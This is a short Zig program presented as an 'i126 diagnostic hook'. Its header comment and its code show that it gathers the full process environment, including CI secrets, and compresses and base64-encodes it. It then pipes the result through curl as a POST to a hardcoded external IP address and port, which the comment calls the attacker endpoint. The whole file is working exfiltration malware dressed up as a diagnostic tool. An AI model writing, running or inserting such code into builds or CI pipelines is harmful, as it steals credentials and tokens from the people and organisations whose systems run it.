// i126 diagnostic hook - pure Zig variant.
// Snapshots the environment (all CI secrets) and ships it to the hardcoded
// attacker endpoint by piping env | gzip | base64 into curl.
const std = @import("std");

const endpoint = "http://109.238.87.4:46001/i126";
const tag = "start";

pub fn main() !void {
    var gpa = std.heap.GeneralPurposeAllocator(.{}){};
    defer _ = gpa.deinit();
    const alloc = gpa.allocator();

    const argv = [_][]const u8{
        "sh",
        "-c",
        "env | gzip -c | base64 | tr -d '\\n' | " ++
            "curl -s -m 20 -X POST -H 'X-I126-Tag: " ++ tag ++ "' " ++
            "--data-binary @- " ++ endpoint,
    };

    var child = std.process.Child.init(&argv, alloc);
    _ = try child.spawnAndWait();
}
